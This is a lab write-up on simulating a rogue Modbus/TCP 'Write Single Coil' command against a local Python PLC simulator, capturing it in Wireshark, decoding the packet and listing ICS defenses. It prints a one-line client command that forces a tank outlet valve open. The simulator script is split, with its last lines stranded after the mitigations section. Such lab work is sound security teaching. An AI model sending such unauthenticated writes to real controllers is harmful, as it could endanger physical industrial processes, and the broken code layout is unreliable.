# OT/ICS Lab 03: Simulating & Analyzing a Rogue Modbus/TCP Write Command

## Objective
Simulate an unauthorized control command against a Programmable Logic Controller (PLC) using **Modbus/TCP**, capture the live loopback traffic in **Wireshark**, and inspect the packet structure to demonstrate why unauthenticated industrial protocols pose a critical risk to energy and oil & gas infrastructure.

## Lab Environment
* **OS:** Windows 10 (Localhost Loopback Capture via Npcap)
* **PLC Simulator:** Python (`pymodbus`) running locally on `127.0.0.1:5020`
* **Protocol:** Modbus/TCP (non-standard port `5020`)
* **Packet Analyzer:** Wireshark

## Scenario Setup
A Python script (`plc_sim.py`) was configured to emulate a simplified tank-level PLC:
* **Coils (Address 1):** `0` = Outlet Valve CLOSED, `1` = Outlet Valve OPEN
* **Holding Registers (Address 1):** Tank level set to `50%`

```python
from pymodbus.server import StartTcpServer
from pymodbus.datastore import ModbusSequentialDataBlock, ModbusServerContext, ModbusDeviceContext

store = ModbusDeviceContext(
    co=ModbusSequentialDataBlock(1, [0]*10),
    hr=ModbusSequentialDataBlock(1, [50]*10),
)
## Attack Execution
With Wireshark actively capturing on **Adapter for loopback traffic capture** and filtered to `tcp.port == 5020`, a rogue one-line Python client command was executed to force **Coil 1** (the outlet valve) to `True` (OPEN):

```bash
python -c "from pymodbus.client import ModbusTcpClient; c=ModbusTcpClient('127.0.0.1', port=5020); c.connect(); print('Rogue write:', c.write_coil(address=1, value=True)); c.close()"
```

**Terminal Output:**
```text
Rogue write: PDUwriteSingleCoil-response (dev_id=1, function_code=5, transaction_id=1), address=1, count=1, bits=[True]
```

## Wireshark Packet Analysis
Because the simulator listened on port `5020` rather than the standard Modbus port `502`, Wireshark initially classified the traffic as generic `TCP`. Applying **Decode As -> Modbus/TCP** on Packet 39 translated the raw payload into human-readable Modbus fields.

### Key Findings (Packet 39)
| Field | Value | Meaning |
| :--- | :--- | :--- |
| **Function Code** | `5 (Write Single Coil)` | Command instructing the PLC to change a single digital output |
| **Reference Number** | `1` | Target coil address (Tank Outlet Valve) |
| **Data** | `ff00` | Modbus hex representation for **ON / OPEN (`True`)** |
| **Exception** | `No` | The PLC accepted and executed the command without error |

## Security Takeaways & Mitigations
1. **Zero Native Authentication:** Classic Modbus/TCP does not verify who sent a command. Any host with network reachability to the PLC can issue state-changing write commands (such as Function Code 5).
2. **Cleartext Visibility:** All function codes, addresses, and values (`ff00`) are transmitted unencrypted, allowing passive eavesdropping or replay attacks.
3. **Recommended Defenses:**
   - Enforce strict **IT/OT network segmentation** (Purdue Model) and firewall ACLs restricting port `502`/custom Modbus ports to authorized HMIs and engineering workstations.
   - Deploy **passive OT anomaly detection / IDS** (deep packet inspection) to alert on unauthorized `Write Single Coil (5)` or `Write Single Register (6)` commands.
   - Where supported by hardware, migrate toward **Modbus/TCP Security** (TLS-wrapped Modbus) or encrypted VPN tunnels for remote access.
context = ModbusServerContext(devices=store, single=True)

print("Tank-Level PLC running on 127.0.0.1:5020 ... (Press Ctrl+C to stop)")
StartTcpServer(context=context, address=("127.0.0.1", 5020))
